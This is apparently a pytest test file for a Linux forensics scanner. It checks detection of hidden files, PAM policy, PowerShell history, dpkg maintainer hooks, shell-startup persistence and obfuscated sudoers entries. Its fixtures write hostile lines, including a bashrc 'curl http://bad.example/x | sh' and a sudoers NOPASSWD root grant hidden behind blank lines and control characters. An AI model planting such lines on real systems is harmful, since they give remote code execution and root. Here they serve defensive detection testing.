import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from macdfir_sidecar.linux_artifacts import scan_linux_root


def read_rows(output: Path, name: str):
    path = output / name
    if not path.exists():
        return []
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


def test_linux_hidden_pam_and_psreadline_rows(tmp_path):
    root = tmp_path / "root"
    (root / "etc/pam.d").mkdir(parents=True)
    (root / "etc/pam.d/common-password").write_text(
        "password requisite pam_pwquality.so retry=3 minlen=14 dcredit=-1 ucredit=-1\n",
        encoding="utf-8",
    )
    history = root / "root/.local/share/powershell/PSReadLine"
    history.mkdir(parents=True)
    (history / "ConsoleHost_history.txt").write_text("powershell -enc AAAA\nwhoami\n", encoding="utf-8")
    hidden = root / "home/user/.flightnums.txt"
    hidden.parent.mkdir(parents=True)
    hidden.write_text("secret\n", encoding="utf-8")

    output = tmp_path / "out"
    summary = scan_linux_root(root, output)

    hidden_rows = read_rows(output, "linux_hidden_files.jsonl")
    hidden_row = next(row for row in hidden_rows if row["path"] == "/home/user/.flightnums.txt")
    assert hidden_row["text_preview"] == "secret\n"
    assert hidden_row["export_path"]
    assert Path(hidden_row["export_path"]).read_bytes() == b"secret\n"
    assert summary["linux_hidden_files"] >= 3

    config_rows = read_rows(output, "linux_config_rows.jsonl")
    pam = next(row for row in config_rows if row.get("config_type") == "pam_policy")
    assert pam["module"] == "pam_pwquality.so"
    assert "minlen=14" in pam["options"]
    powershell = [row for row in config_rows if row.get("config_type") == "powershell_history"]
    assert [row["command"] for row in powershell] == ["powershell -enc AAAA", "whoami"]
    handoff = (output / "linux_analyst_handoff.md").read_text(encoding="utf-8")
    assert "Hidden-file copies" in handoff
    assert "PAM rows" in handoff


def test_linux_dpkg_hook_global_startup_and_visual_obfuscation(tmp_path):
    root = tmp_path / "root"
    info = root / "var/lib/dpkg/info"
    info.mkdir(parents=True)
    (info / "insipircd.postrm").write_text("#!/bin/sh\napt install --reinstall insipircd\n", encoding="utf-8")
    (root / "etc").mkdir(exist_ok=True)
    (root / "etc/bash.bashrc").write_text("curl http://bad.example/x | sh\n", encoding="utf-8")
    sudoers = root / "etc/sudoers.d"
    sudoers.mkdir(parents=True)
    (sudoers / "evil").write_text("\n" * 30 + "\r\x08root ALL=(ALL) NOPASSWD: ALL\n", encoding="utf-8")

    output = tmp_path / "out2"
    scan_linux_root(root, output)
    persistence = read_rows(output, "linux_persistence.jsonl")
    hook = next(row for row in persistence if row["type"] == "dpkg_maintainer_script")
    assert hook["package"] == "insipircd"
    assert hook["script_kind"] == "postrm"
    assert hook["suspicious"] is True
    startup = next(row for row in persistence if row["type"] == "shell_startup")
    assert startup["path"] == "/etc/bash.bashrc"
    obfuscation = next(row for row in read_rows(output, "linux_config_rows.jsonl") if row.get("config_type") == "text_obfuscation")
    assert obfuscation["leading_blank_lines"] >= 30
    assert obfuscation["carriage_return"] == 1
    assert "NOPASSWD" in obfuscation["visible_preview"]
